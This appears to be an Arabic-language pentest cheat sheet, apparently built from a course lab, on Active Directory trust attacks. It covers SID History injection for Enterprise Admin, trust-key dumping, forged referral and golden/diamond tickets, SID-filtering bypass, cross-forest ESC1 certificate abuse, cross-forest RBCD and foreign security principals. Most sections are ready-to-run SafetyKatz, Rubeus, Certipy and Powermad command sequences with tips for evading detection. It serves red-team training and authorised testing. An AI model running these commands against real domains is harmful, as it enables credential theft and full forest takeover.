# 🌐 Active Directory – Trust Attacks (Cross-Domain & Cross-Forest)

> 📝 نوتة الهجوم عبر الـ Trusts: من **Child لـ Forest Root** (Enterprise Admin)، وعبر الـ **External / Forest trusts** (SID Filtering وإزاي تتعامل معاه)، و **Cross-Forest RBCD**، و **Foreign Security Principals**، و **PAM Trust**، و **Trust Account**، و **Trust Transitivity**. كل تقنية معاها الفكرة بالصور، الأوامر، والـ OPSEC.
> ⚠️ للاستخدام في اللابات والاختبارات المصرّح بيها فقط.
> 💡 الرسومات المكتوبة `mermaid`: في Notion دوس على الـ block واختار **Preview**. أنواع الـ trusts واتجاهها والـ enumeration بتاعها موجودين في نوتة **AD-Enumeration-Cheatsheet**.

## 🔑 مفتاح OPSEC

| الرمز | المعنى |
|---|---|
| 🟢 | هادي — صعب الكشف |
| 🟡 | متوسط — ممكن يتسجّل |
| 🔴 | صاخب — بيتكشف بسهولة (MDI / SIEM) |

---

# 🧭 0. الصورة الكبيرة

| نوع الـ Trust | SID Filtering؟ | الهجوم | النتيجة |
|---|---|---|---|
| **Parent-Child / Tree-Root** (جوه الـ forest) | ❌ لأ | Trust key أو krbtgt + **SID History (519)** | **Enterprise Admin** على الـ forest كله |
| **External** | ✅ أيوه (RID < 1000 بيتشال) | Trust key ← referral TGT | الـ resources **المشاركة صراحةً** بس |
| **Forest** (من غير SID history) | ✅ أيوه | Trust key، RBCD، FSPs، ACLs | حسب الصلاحيات المتاحة |
| **Forest + SID History مفعّل** | ⚠️ جزئي (RID ≥ 1000 بيعدّي) | Trust key + SID لجروب **RID > 1000** | صلاحيات الجروب ده في الـ forest التانية |
| **PAM Trust** (Bastion ↔ Production) | — | Shadow Principals | **EA/DA على الـ Production** |

> 💡 **القاعدة الذهبية:** الـ **Forest** هو الـ security boundary، مش الدومين. أي DA في أي child domain = **EA على الـ forest كله** (ده "working as intended" مش misconfiguration).

---

# 🧱 الأساسيات: Direction و Transitivity و Types و Trust Key

## TDO (Trusted Domain Object)

📌 كل trust بيتخزّن في AD كـ **Trusted Domain Object** (`objectClass=trustedDomain`) جوه `CN=System` في الدومين. الـ TDO فيه نوع الـ trust واتجاهه والـ **`trustAttributes`** (transitivity، SID filtering، delegation...)، يعني كل اللي بيحدد الـ DCs هيثقوا في بعض إزاي.

```powershell
Get-ADTrust -Filter * | select Source,Target,Direction,TrustAttributes,ForestTransitive,IntraForest,DisallowTransivity,SelectiveAuthentication,SIDFilteringForestAware,SIDFilteringQuarantined,TGTDelegation   # AD Module
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -Properties * | select name,trustDirection,trustAttributes,objectGUID
Get-DomainTrust ; Get-ForestTrust                                                       # PowerView
nltest /domain_trusts /all_trusts /v                                                    # native
```

## اتجاه الـ Trust ≠ اتجاه الوصول

| المصطلح | معناه |
|---|---|
| **Trusting domain** (Resource domain) | الدومين اللي بيثق ← الـ resources عنده، والـ trust عنده **Outbound** |
| **Trusted domain** (Account domain) | الدومين اللي متوثّق فيه ← يوزرزه بيوصلوا للتاني، والـ trust عنده **Inbound** |
| **Bidirectional** | في الحقيقة **2 trusts** (واحد في كل اتجاه)، وكل دومين trusting و trusted في نفس الوقت |

📌 **الشرح:** في الهجوم اللي يهمك هو **اتجاه الوصول** مش اتجاه الـ trust (harmj0y). لو `A` بيثق في `B`: من `A` الـ trust هيظهر **Outbound**، ومن `B` هيظهر **Inbound**، والوصول من `B` لـ `A`.

## الـ Transitivity

![رسمتك للـ transitivity](images/trust-transitivity-sketch.png)
*رسمتك: (1) لو `A ← B` non-transitive، `A` مش هيوصل لـ `C` حتى لو `B ↔ C` (X). (2) و(3) لما الـ trusts transitive الوصول بيعدّي عبر `B` في الاتجاهات اللي الـ trusts بتسمح بيها.*

- **Non-transitive:** يستخدمه **الطرفين بس**؛ دومين تالت عنده trust مع واحد منهم مش هيقدر يعدّي.
- **Transitive:** بيشتغل **كوبري** لأي دومين متوصّل بيه.
- ⚠️ **(dirkjanm)** الـ transitivity بتشتغل **جوه الـ forest بس**. الـ **forest trust** نفسه مش بيتسلسل: لو `A ↔ B` و `B ↔ C` (forest trusts) يبقى **`A` مش بيوصل لـ `C`**. الـ forest التانية بتقبل بس الـ SIDs اللي في `msDS-TrustForestTrustInfo` (بتتحدّث كل ~24 ساعة).
- 🔬 **CVE-2020-0665 (dirkjanm):** ثغرة كانت بتعدّي الـ non-transitivity دي (SID دومين وهمي في الـ trust info ← local admin على سيرفر في الـ forest التانية). اتقفلت **فبراير 2020**: الأجهزة بقت ترفض SIDs محلية لدومينها جوه الـ ticket (Event **4675**).

## أنواع الـ Trusts

| النوع | فين | الاتجاه | Transitive؟ | بيتعمل إزاي | SID Filtering افتراضي |
|---|---|---|---|---|---|
| **Parent-Child** | نفس الـ forest / الشجرة | ↔ | ✅ | تلقائي | ❌ (جوه الـ forest) |
| **Tree-Root** | نفس الـ forest، شجرة جديدة | ↔ | ✅ | تلقائي | ❌ |
| **Shortcut** (cross-link) | نفس الـ forest | ← أو ↔ | ✅ | يدوي (تقصير الـ referrals) | ❌ |
| **Forest** | بين root domains لـ forests | ← أو ↔ | ✅ بين الـ forestين بس | يدوي | ✅ |
| **External** | دومين معيّن برّه الـ forest | ← أو ↔ | ❌ | يدوي | ✅ (quarantine) |
| **Realm** (MIT) | Kerberos realm مش Windows | ← أو ↔ | حسب الإعداد | يدوي | — |

## الـ Trust Key وحساب الـ Trust

![حسابات الـ trust في trust ثنائي الاتجاه](images/diag-trust-keys-accounts.png)
*كل دومين فيه **TDO** للدومين التاني و **حساب trust** اسمه **NetBIOS بتاع الدومين التاني + `$`**: في `sevenkingdoms.local` هتلاقي **`ESSOS$`**، وفي `essos.local` هتلاقي **`SEVENKINGDOMS$`**. الـ "باسورد" (NT hash) بتاع الحساب ده = **الـ trust key**.*

- الـ **trust key** بيتعمل مع الـ trust، وبيشفّر الـ **inter-realm (referral) TGTs** اللي بتعدّي بين الدومينين.
- كل اتجاه ليه مفتاح **[In]** و **[Out]**. أول **30 يوم** الاتنين نفس الباسورد (نفس الـ RC4)، وبعد كده بيختلفوا، ومفاتيح الـ AES ليها salt مختلف لكل اتجاه (dirkjanm).
- `lsadump::trust /patch` بيوريك الـ [In] والـ [Out]، و DCSync للـ TDO بالـ GUID أو لحساب الـ `$` بيجيب مفاتيح جانب واحد بس ← استخدم المفتاح الصح للاتجاه اللي بتزوّره.
- حساب الـ trust بيتعامل في الدومين التاني كـ **Domain User** عادي (قسم 7️⃣)، ويقدر يضيف لحد **10 أجهزة** (قسم 4️⃣).

```powershell
SafetyKatz.exe "lsadump::trust /patch" "exit"                                    # على DC: [In] و [Out] لكل trust
SafetyKatz.exe "lsadump::dcsync /user:dcorp\mcorp$" "exit"                        # حساب الـ trust
Get-ADReplAccount -SamAccountName eu$ -Server us-dc                              # DSInternals
```

## الـ `trustAttributes` (MS-ADTS)

| الـ Flag | القيمة | المعنى | في `Get-ADTrust` |
|---|---|---|---|
| `NON_TRANSITIVE` | `0x1` | الـ trust مش transitive (External / Realm) | `DisallowTransivity` |
| `UPLEVEL_ONLY` | `0x2` | Windows 2000 وأحدث بس | `UplevelOnly` |
| `QUARANTINED_DOMAIN` | `0x4` | الدومين في quarantine ← SID Filtering صارم | `SIDFilteringQuarantined` |
| `FOREST_TRANSITIVE` | `0x8` | forest trust بين root domains | `ForestTransitive` |
| `CROSS_ORGANIZATION` | `0x10` | trust مع منظمة تانية ← **Selective Authentication** | `SelectiveAuthentication` |
| `WITHIN_FOREST` | `0x20` | الدومين التاني في نفس الـ forest | `IntraForest` |
| `TREAT_AS_EXTERNAL` | `0x40` | الـ forest trust يتعامل كـ external في الـ SID filtering ← **SID History متاح (RID ≥ 1000)** | `SIDFilteringForestAware` |
| `USES_RC4_ENCRYPTION` | `0x80` | Realm (MIT) trust بيستخدم RC4 | `UsesRC4Encryption` |
| `USES_AES_KEYS` | `0x100` | الـ TGTs عبر الـ trust بـ AES | `UsesAESKeys` |
| `CROSS_ORGANIZATION_NO_TGT_DELEGATION` | `0x200` | التذاكر عبر الـ trust **مينفعش** تتعمل لها delegation | — |
| `PIM_TRUST` | `0x400` | مع `0x40` ← **PAM trust**: حتى الـ SIDs المميزة بتعدّي | — |
| `CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION` | `0x800` | التذاكر عبر الـ trust **مسموح** لها بـ delegation (بعد KB4490425) | — |
| `DISABLE_AUTH_TARGET_VALIDATION` | `0x1000` | يقفل التحقق من اسم الدومين في NTLM pass-through | — |

📌 **الشرح:** القيم من MS-ADTS. الربط بأسماء خصائص `Get-ADTrust` مش مكتوب صراحةً في docs مايكروسوفت (و `TGTDelegation` بالذات سيبته فاضي لأني مش متأكد هو بيقرا أنهي bit، فبص على `0x200` / `0x800` في `TrustAttributes` نفسها)، بس الدليل عليه واضح: الـ PAM trust في بلوج labofapenetrationtester ظاهر عليه `TrustAttributes = 1096` = `0x400 + 0x40 + 0x8` ومعاه `SIDFilteringForestAware = True` و `ForestTransitive = True`. والكورس نفسه بيقول: **`SIDFilteringForestAware = True` يعني SID History متاح عبر الـ forest trust**.

> 🧪 **مثال تطبيقي: اقرا أي trust في 30 ثانية**
> `Get-ADTrust -Filter *` ← لكل trust بص على: **Direction** (مين بيوصل لمين) ← **IntraForest** (True = جوه الـ forest ← SID History شغال ← child = root) ← **ForestTransitive / DisallowTransivity** (forest ولا external) ← **SIDFilteringForestAware** (True = جروبات RID ≥ 1000 قابلة للحقن) ← **SIDFilteringQuarantined** (True = صارم) ← **SelectiveAuthentication** (True = لازم "Allowed to authenticate") ← **TrustAttributes فيها `0x800`؟** (TGT delegation مفتوح عبر الـ trust ← Unconstrained + coercion عبر الـ forest ممكن).

---

# 1️⃣ Kerberos عبر الـ Trusts (Referral / Inter-realm TGT)

📌 **الفكرة:** الـ Parent DC بيثق في الـ referral TGT **لأنه متشفّر بالـ trust key** — نفس فكرة الـ Golden Ticket بالظبط. اللي معاه الـ **trust key** يقدر يزوّر referral TGT **بأي محتوى** (بما فيه SID History).

> 🧪 **مثال تطبيقي: شوف الـ referral بعينك**
> كـ `studentx` في `dollarcorp`: `dir \\mcorp-dc.moneycorp.local\SYSVOL` ← بعدها `klist` هتلاقي 3 تذاكر: `krbtgt/DOLLARCORP.MONEYCORP.LOCAL` (الـ TGT بتاعك)، و `krbtgt/MONEYCORP.LOCAL` (الـ **inter-realm referral TGT** اللي الـ DC بتاعك اداهولك متشفّر بالـ trust key)، و `cifs/mcorp-dc.moneycorp.local` (من DC الـ root). التذكرة التانية دي هي اللي بنزوّرها في هجمات الـ trust key.

---

# 2️⃣ Child ← Parent (Forest Root): Enterprise Admin

## الفكرة: SID History

**`sIDHistory`** خاصية في اليوزر معمولة عشان الـ migration: لما يوزر يتنقل من دومين لدومين بياخد SID جديد والـ SID القديم بيتحط في `sIDHistory` ← فيحتفظ بصلاحياته القديمة. الـ PAC جوه التذكرة بيشيل الـ SIDs دي (حقل **ExtraSids**).

🎯 **الاستغلال:** نزوّر تذكرة فيها **`/sids:<SID بتاع Enterprise Admins (RID 519) في الـ root>`** ← الـ root DC بيشوفنا **Enterprise Admin**. جوه الـ forest **مفيش SID Filtering** ← الـ SID بيعدّي. طريقتين:

## 2.1 Trust Key (Trust Tickets)

**1) طلّع الـ trust key** (المفتاح **[In]** من الـ child للـ parent):

```text
SafetyKatz.exe "lsadump::trust /patch" "exit"                       # على الـ child DC
SafetyKatz.exe "lsadump::dcsync /user:dcorp\mcorp$" "exit"           # حساب الـ trust = اسم الـ parent + $
SafetyKatz.exe "lsadump::lsa /patch" "exit"
```

```powershell
# أو: الـ Trusted Domain Object (TDO) + DCSync بالـ GUID
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' | select name,objectguid
SafetyKatz.exe "lsadump::dcsync /guid:{<objectguid>}" "exit"
```

**2) زوّر الـ referral TGT واستخدمه:**

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

```powershell
Rubeus.exe silver /service:krbtgt/<PARENT.DOMAIN> /aes256:<trust key> /sid:<child domain SID> /sids:<parent SID>-519 /ldap /user:Administrator /nowrap
Rubeus.exe asktgs /service:http/mcorp-dc.MONEYCORP.LOCAL /dc:mcorp-dc.MONEYCORP.LOCAL /ptt /ticket:<FORGED TICKET>
winrs -r:mcorp-dc.moneycorp.local cmd
```

| الـ option | معناه |
|---|---|
| `silver` | بنزوّر "TGS" للخدمة `krbtgt/<الدومين التاني>` = الـ referral TGT |
| `/rc4` أو `/aes256` | الـ hash / المفتاح بتاع الـ **trust** |
| `/sid` | SID الدومين **الحالي** (الـ child) |
| `/sids` | SID جروب **Enterprise Admins** في الـ parent (`<parent SID>-519`) |
| `/ldap` | يجيب بيانات الـ PAC من DC الدومين الحالي (عشان التذكرة تبان حقيقية) |
| `/user` | اليوزر اللي بنعمل التذكرة باسمه |

## 2.2 krbtgt الـ Child (الأسهل)

```powershell
# Golden ticket + SID History لـ Enterprise Admins
Rubeus.exe golden /user:Administrator /id:500 /domain:us.techcorp.local /sid:<child SID> /groups:513 /sids:<root SID>-519 /aes256:<child krbtgt AES> /ptt
SafetyKatz.exe "kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:<child SID> /sids:<root SID>-519 /krbtgt:<child krbtgt NTLM> /ptt" "exit"
```

📌 **أهدى (OPSEC) — انتحل هوية الـ DC نفسه:**

```powershell
# اليوزر = حساب الـ DC، والـ SIDs = Domain Controllers (516) في الـ root + Enterprise Domain Controllers (S-1-5-9)
Rubeus.exe golden /user:dcorp-dc$ /id:1000 /domain:dollarcorp.moneycorp.local /sid:<child SID> /groups:513 /sids:<root SID>-516,S-1-5-9 /aes256:<child krbtgt AES> /dc:DCORP-DC.dollarcorp.moneycorp.local /ptt
SafetyKatz.exe "lsadump::dcsync /user:mcorp\krbtgt /domain:moneycorp.local" "exit"

# أو Diamond ticket بنفس الـ SIDs (أهدى حاجة – تذكرة حقيقية متعدّلة)
Rubeus.exe diamond /krbkey:<child krbtgt AES> /tgtdeleg /enctype:aes /ticketuser:dcorp-dc$ /ticketuserid:1000 /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /sids:<root SID>-516,S-1-5-9 /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

📌 **ليه أهدى؟** حساب DC بيعمل **replication** مع الـ root DC ده شيء **طبيعي جدًا** ← الـ DCSync من "DC" مش شاذ. أما Administrator من الـ child بيعمل DCSync على الـ root = alert واضح. والـ Diamond بيتجنّب كمان شكل التذكرة المزوّرة على الـ child DC والـ root DC.

🕵️ **OPSEC:** 🔴 تذكرة فيها SID History لـ **519** من child domain = MDI بيكشفها ("Suspicious SID History"). نسخة الـ **DC identity (516 + S-1-5-9)** و الـ **Diamond** أهدى بكتير.

## 2.3 من غير trust key ولا krbtgt: Unconstrained Delegation

لو عندك سيرفر **Unconstrained Delegation** في الـ child، تقدر تجبر **الـ root DC** يعمل authentication عليه (Printer Bug) وتاخد الـ TGT بتاعه ← DCSync على الـ root. التفاصيل في نوتة **AD-Kerberos-Delegation**.

---

# 3️⃣ External Trusts و Forest Trusts: SID Filtering

## 3.1 الـ Trust Key عبر الـ External Trust

```powershell
SafetyKatz.exe "lsadump::trust /patch" "exit"         # على الـ DC اللي عليه الـ external trust
Rubeus.exe silver /service:krbtgt/<CURRENT or TARGET realm> /rc4:<trust key> /sid:<current domain SID> /ldap /user:Administrator /nowrap
Rubeus.exe asktgs /service:cifs/eurocorp-dc.eurocorp.LOCAL /dc:eurocorp-dc.eurocorp.LOCAL /ptt /ticket:<FORGED TICKET>
dir \\eurocorp-dc.eurocorp.local\SharedwithDCorp\
```

## 3.2 SID Filtering والثغرة (RID > 1000)

📌 **الفكرة:** الـ **SID Filtering** بيشيل الـ SIDs **عالية الصلاحية** من الـ SID History في أي TGT بيعدّي **حدود الـ forest** ← مينفعش تبقى Enterprise Admin في الـ forest التانية بالحيلة اللي فوق.

⚠️ **الثغرة (من جدول MS-PAC):** الـ SIDs اللي شكلها `S-1-5-21-<Domain>-R` و **R ≥ 1000** (يوزرز وجروبات معمولة يدوي) **مش بتتفلتر** على الـ domain والـ **external** trust boundaries. يعني لو الـ trust **external** أو **forest trust ومعاه SID History مفعّل** (`/enablesidhistory:yes` — بيظهر كـ **`SIDFilteringForestAware = True`**)، تقدر تحقن SID لـ **جروب RID > 1000** في الـ forest التانية وتاخد صلاحياته.

![SID Filtering – إيه اللي بيعدّي](images/diag-trust-sid-filtering.png)
*الـ ExtraSids اللي في التذكرة بتعدّي ولا لأ حسب نوع الـ trust: **جوه الـ forest** مفيش filtering (إلا لو Quarantined) ← **Forest trust افتراضي** صارم ← **Forest trust + SID History** (`SIDFilteringForestAware`) جروبات **RID ≥ 1000** بتعدّي ← **PAM trust** حتى الـ EA بيعدّي ← **External** الـ SIDs العالية بتتشال.*

| `IntraForest` | `SIDFilteringForestAware` | `SIDFilteringQuarantined` | يعني إيه | الهجوم |
|---|---|---|---|---|
| True | — | False | جوه الـ forest، مفيش filtering | `/sids:<root>-519` ← **EA** (قسم 2️⃣) |
| True | — | True | quarantine يدوي (نادر) | الـ SIDs الغريبة بتتشال |
| False | False | False | forest trust افتراضي | وصول كـ نفسك بس + ACLs / FSPs |
| False | True | False | forest trust + `/enablesidhistory:yes` | جروب **RID ≥ 1000** في `/sids` (EUAdmins 1106) |
| False | True + `PIM_TRUST` | False | PAM trust | Shadow Principal ← **EA** في الـ production (قسم 6️⃣) |
| False | False | True | external trust (quarantine) | وصول كـ نفسك بس |

```powershell
Get-ADTrust -Filter *                                     # SIDFilteringForestAware = True ← SID History مفعّل
Get-ADGroup -Filter 'SID -ge "S-1-5-21-<target domain>-1000"' -Server euvendor.local   # جروبات RID >= 1000

Rubeus.exe silver /user:Administrator /ldap /service:krbtgt/eu.local /aes256:<trust key> /sids:<euvendor SID>-1106 /nowrap   # 1106 = EUAdmins
Rubeus.exe asktgs /service:host/euvendor-net.euvendor.local /dc:euvendor-dc.euvendor.local /ptt /ticket:<ticket>
winrs -r:euvendor-net.euvendor.local cmd
```

🕵️ **OPSEC:** 🟡 referral TGT مزوّر شكله طبيعي للـ DC التاني. MDI ممكن يكشف SID History غريب.

## 3.3 الـ AD CS عبر الـ Forest

[![GitHub](https://img.shields.io/badge/GitHub-ly4k%2FCertipy-181717?logo=github)](https://github.com/ly4k/Certipy)

📌 **الفكرة:** AD CS ممكن يتظبط لـ **cross-forest enrollment**: forest واحدة فيها الـ PKI (resource forest) والـ forests التانية (account forests) بتثق في الـ CA بتاعها. بيتعمل في الدمج بين الشركات، أو PKI مركزي لأكتر من forest، أو وصول vendors وشركاء. خطوات الإعداد:
- resource forest + **bidirectional trust** مع الـ account forests.
- تفعيل **LDAP referral** على الـ enterprise CAs.
- إضافة حساب جهاز الـ CA لجروب **Cert Publishers** في كل account forest.
- نشر الـ root CA certificate في الـ account forests.
- مزامنة الـ templates وباقي الـ PKI objects بـ **PKISync**.

🎯 **الاستغلال:** لو الـ CA بتاع الـ forest بتاعتك **متوثّق فيه** في forest تانية، و فيه template ضعيف (ESC1 = **EnrolleeSuppliesSubject**) إنت تقدر تعمل enroll فيه ← تطلب شهادة بـ UPN **أدمن الـ forest التانية** ← PKINIT هناك ← **EA في الـ forest التانية**.

![Cross-Forest AD CS](images/diag-crossforest-adcs.png)
*(1) الـ CA بتاعنا (`TECHCORP-DC-CA`) منشور في `Enrollment Services` بتاعة `usvendor` ← (2) SID الـ Administrator هناك ← (3-4) شهادة من template ضعيف بـ UPN `administrator@usvendor.local` ← (5-6) PKINIT على `usvendor-dc` ← TGT + NT hash.*

```powershell
# 1) الـ CAs اللي usvendor.local بتثق فيها
Get-ADObject -SearchBase "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=usvendor,DC=local" -Filter * -Server usvendor.local
```

```bash
# 2) SID الـ Administrator في الـ forest التانية (بتذكرة pawadmin – ccache)
export KRB5CCNAME=/mnt/c/AD/Tools/pawadmin@US.TECHCORP.LOCAL.ccache
certipy account -k -u pawadmin@us.techcorp.local -user administrator -target usvendor-dc.usvendor.local read
# 3) شهادة بـ UPN أدمن usvendor من template ضعيف على الـ CA بتاعنا (+ الـ SID للـ strong mapping)
certipy req -k -u pawadmin@us.techcorp.local -ca TECHCORP-DC-CA -target techcorp-dc.techcorp.local -template <WEAK_TEMPLATE> -upn administrator@usvendor.local -sid <usvendor Administrator SID>
# 4) PKINIT على DC الـ forest التانية ← TGT + NT hash
certipy auth -pfx administrator.pfx -dc-ip <usvendor-dc IP>
```

📌 **الشرح:**
- `pawadmin` عنده **enrollment rights** على الـ template، والـ template عليه **EnrolleeSuppliesSubject** ← تقدر تكتب أي UPN (ESC1).
- `-sid` بيحط الـ SID في الشهادة عشان الـ **strong certificate mapping** (KB5014754) على DCs متحدّثة.

🕵️ **OPSEC:** 🟡 طلب الشهادة بيتسجّل على الـ CA (Event 4886/4887) والـ UPN فيه مختلف عن الطالب، ده واضح لأي حد بيراجع الـ issued certificates. PKINIT = 4768 بـ pre-auth type 16.

---

# 4️⃣ Cross-Forest RBCD

[![GitHub](https://img.shields.io/badge/GitHub-Kevin--Robertson%2FPowermad-181717?logo=github)](https://github.com/Kevin-Robertson/Powermad)
[![GitHub](https://img.shields.io/badge/GitHub-MichaelGrafnetter%2FDSInternals-181717?logo=github)](https://github.com/MichaelGrafnetter/DSInternals)

📌 **الفكرة:** RBCD بيشتغل عبر الـ forest trust. وأحلى حاجة: **حساب الـ trust** (`EU$` مثلًا) بيتعامل في الـ forest التانية كـ **Domain User** ← يقدر يضيف لحد **10 أجهزة** (MachineAccountQuota).

![Cross-Forest RBCD](images/diag-cross-forest-rbcd.png)
*(1) ACEs في `eu.local` بالـ SID بتاعك ← `fileadmin` عنده Write على `eu-file` ← (2) DCSync لحساب الـ trust `eu$` ← (3) TGT بيه (Domain User في `eu.local`) ← جهاز جديد بالـ MAQ ← (4) RBCD على `eu-file` ← (5-7) S4U على `eu-dc` ← administrator على `eu-file`.*

```powershell
# 1) دوّر على ACLs ليك في الـ forest التانية بالـ SID (الاسم مش هيتحل عبر الـ trust)
Get-DomainObjectAcl -Domain eu.local -ResolveGUIDs | ?{$_.SecurityIdentifier -match '<your user SID>'}

# 2) مفاتيح حساب الـ trust (DCSync من الدومين بتاعك)
Get-ADReplAccount -SamAccountName eu$ -Server us-dc

# 3) بيه، اعمل جهاز جديد في eu.local (Powermad – بنفس طريقة تسمية أجهزتهم)
Rubeus.exe asktgt /user:eu$ /aes256:<eu$ AES256> /domain:eu.local /opsec /ptt        # TGT لحساب الـ trust = Domain User في eu.local
. C:\AD\Tools\Powermad\Powermad.ps1
New-MachineAccount -Domain eu.local -MachineAccount eu-wkstnX -Password $(ConvertTo-SecureString '<machine password>' -AsPlainText -Force) -Verbose

# 4) ظبّط RBCD على الهدف للجهاز الجديد (من session بتذكرة fileadmin اللي عنده Write على eu-file)
Set-ADComputer -Identity eu-file -Server eu.local -PrincipalsAllowedToDelegateToAccount 'eu-wkstnX$'

# 5) مفتاح الجهاز الجديد ← TGT ليه
Rubeus.exe hash /user:eu-wkstnX$ /password:<machine password> /domain:eu.local
Rubeus.exe asktgt /user:eu-wkstnX$ /aes256:<eu-wkstnX$ AES256> /domain:eu.local /opsec /force /outfile:C:\AD\Tools\eu-wkstnX.kirbi

# 6) S4U عبر الـ forest ← ادخل
Rubeus.exe s4u /user:eu-wkstnX$ /domain:eu.local /msdsspn:cifs/eu-file.eu.local /impersonateuser:administrator /altservice:http,host,cifs /dc:eu-dc.eu.local /ptt /ticket:C:\AD\Tools\eu-wkstnX.kirbi
klist
winrs -r:eu-file.eu.local cmd
```

📌 **الشرح:**
- `asktgt /user:eu$`: الـ AES key بتاع حساب الـ trust جه من `Get-ADReplAccount` (خطوة 2) ← تذكرة كـ Domain User في eu.local.
- `Rubeus hash`: بيحوّل باسورد الجهاز اللي إنت اخترته لـ AES256 عشان الـ `asktgt` يبقى بـ AES (أهدى من RC4).
- `/altservice:http,host,cifs`: من نفس التذكرة تاخد CIFS (ملفات) و HTTP (WinRM) و HOST.
- 💡 **مثال للتسمية:** trust بين `Test.local ⇄ Corp.local` ← في `Test.local` هتلاقي حساب **`CORP$`** وفي `Corp.local` حساب **`TEST$`**. حساب `TEST$` ده جوه Corp.local = يوزر عادي يقدر يضيف 10 أجهزة.

📌 **ليه جهاز جديد بدل جهازنا؟** الكورس بيقول إن Rubeus **بيفشل في الـ s4u عبر الـ forests** لو استخدمت جهاز من الـ forest بتاعك ← لازم الجهاز يكون **في الـ forest المستهدفة**.

🕵️ **OPSEC:** 🔴 إنشاء computer account (Powermad) **مش OPSEC safe** (Event 4741) — الكورس نفسه بيقول كده.

---

# 5️⃣ Foreign Security Principals (FSPs) و ACLs عبر الـ Forest

📌 **الفكرة:**
- **FSP** = بيمثّل principal من **forest تانية** (أو identities خاصة زي Authenticated Users). بيتخزّن **الـ SID بس** في container الـ **ForeignSecurityPrincipals** ويتحل عن طريق الـ trust.
- الـ FSPs بتسمح تضيف principals من برّه لـ **Domain Local groups** ← يوصلوا لـ resources.
- كتير بتتنسي أو بتتظبط غلط أو صعب تتنضف ← **فرصة**.
- **ACLs:** ممكن principal من forest تانية ياخد صلاحيات **مباشرة في ACL** ← ده **مش بيظهر** في container الـ FSP (اللي بيتملي بس لما يتضاف لجروب).

## 5.0 خلفية لازمة: أنواع ونطاقات الجروبات (Groups)

📌 **الجروب** object بيجمع users وcomputers وجروبات تانية عشان تدّيهم صلاحيات أو تعمل delegation لمهام إدارية أو قوائم إيميل. فيه **نوعين**:
- **Security group:** بيدّي صلاحيات (security principal، بيتحط في الـ DACL). ده اللي يهمنا في الهجوم.
- **Distribution group:** قوائم إيميل (Exchange / Outlook) بس، **مينفعش** يدّي صلاحيات.

| النطاق (Scope) | الأعضاء منين | يتستخدم في صلاحيات فين | الفكرة |
|---|---|---|---|
| **Global** | دومينه **بس** | أي دومين في الـ forest أو trusted | **"مين"** اليوزر (قسم / دور): `Finance_Users` |
| **Domain Local** | **أي دومين** + **forests متوثّق فيها** (كـ FSP) | دومينه بس | **"يوصل لإيه"** (resource): `FileServer_Finance_Read` |
| **Universal** | أي دومين في **نفس الـ forest** | أي دومين في الـ forest | يجمع Global groups من دومينات مختلفة (متخزّن في الـ GC) |

![AGDLP / AGUDLP](images/diag-agdlp.png)
*نموذج **AGDLP**: **A**ccount ← **G**lobal (مين) ← **D**omain **L**ocal (يوصل لإيه) ← **P**ermission. وفي أكتر من دومين **AGUDLP**: Global من كل دومين ← **U**niversal ← Domain Local. 🎯 للمهاجم: الـ principal من **forest تانية** مينفعش يدخل غير **Domain Local** (ومنها Builtin زي `Administrators`) ← دوّر هناك.*

![تحويل الـ scope](images/group-scope-conversion.png)
*تحويل الـ scope: **Global ← Universal** لو مش عضو في Global تاني، **Universal ← Global** لو مافيهوش Universal أعضاء، **Domain Local ← Universal** لو مافيهوش Domain Local أعضاء، **Universal ← Domain Local** مسموح دايمًا، و **Global ↔ Domain Local** مباشرة ممنوع (عدّي على Universal).*

```powershell
Get-ADGroup -Filter * -Properties GroupScope,GroupCategory | select Name,GroupScope,GroupCategory          # AD Module
Get-DomainGroup -Properties samaccountname,grouptype                                                       # PowerView
Get-ADGroup -Filter {GroupScope -eq "DomainLocal"} | select Name                                        # فين الـ FSPs ممكن تكون
```

## 5.1 الـ FSPs والـ ACLs الخارجية

![Foreign Security Principals](images/diag-fsp.png)
*principal من forest تانية بيوصل بطريقتين: **عضوية في Domain Local group** (بيتعمل له FSP object في `CN=ForeignSecurityPrincipals`) أو **ACE مباشر في ACL** (من غير FSP object ← لازم تدوّر بالـ SID).*

```powershell
# FSPs
Find-ForeignGroup -Verbose                      # PowerView
Find-ForeignUser -Verbose
Get-ADObject -Filter {objectClass -eq "foreignSecurityPrincipal"}     # AD Module

# ACLs لـ principals من برّه
Find-InterestingDomainAcl -Domain dbvendor.local
```

### Enumeration الـ FSPs بالتفصيل

```powershell
# 1) الـ trust واتجاهه (من db.local)
Get-ADTrust -Filter * | select Source,Target,TGTDelegation,TrustAttributes,Direction,DisallowTransivity,ForestTransitive,IntraForest,SelectiveAuthentication,SIDFilteringForestAware,SIDFilteringQuarantined
# 2) SID الدومين التاني (عشان تعرف الـ FSPs بتوعه)
Get-ADDomain -Server dbvendor.local | select DomainSID
# 3) كل الـ FSPs في db.local
Get-ADObject -Filter {objectClass -eq "foreignSecurityPrincipal"} | select -Expand DistinguishedName
# 4) مين صاحب الـ SID ده في dbvendor؟
Get-ADUser -Server dbvendor.local -Identity S-1-5-21-<dbvendor>-5104
# 5) الـ FSP ده عضو في أنهي جروبات عندنا؟
$fsp = 'CN=S-1-5-21-<dbvendor>-5104,CN=ForeignSecurityPrincipals,DC=db,DC=local'
Get-ADGroup -LDAPFilter "(member=$fsp)" | select Name,DistinguishedName,GroupScope,GroupCategory
# PowerView: كل الجروبات اللي فيها أعضاء من برّه
Find-ForeignGroup -Verbose
```

📌 **الشرح:** الـ FSPs لازم تتراجع وتتشال لو مش محتاجينها، لأنها ممكن تكون عالية الصلاحية جدًا ومحدش واخد باله منها (حسابات من forest تانية ليها حقوق في الـ forest بتاعتك).

---

# 6️⃣ PAM Trust (Bastion / Red Forest)

📌 **الفكرة:** الـ **PAM trust** بيتعمل بين **Bastion forest** (Red Forest) و الـ **Production forest** اللي بيديرها. بيسمح بإدارة الـ production **بصلاحيات عالية من غير credentials الـ production** — عن طريق **Shadow Principals** في الـ bastion **متربطة بـ SIDs جروبات DA / EA في الـ production**. لو اخترقت الـ bastion أو عضو في Shadow Principal ← **الـ production كلها**.

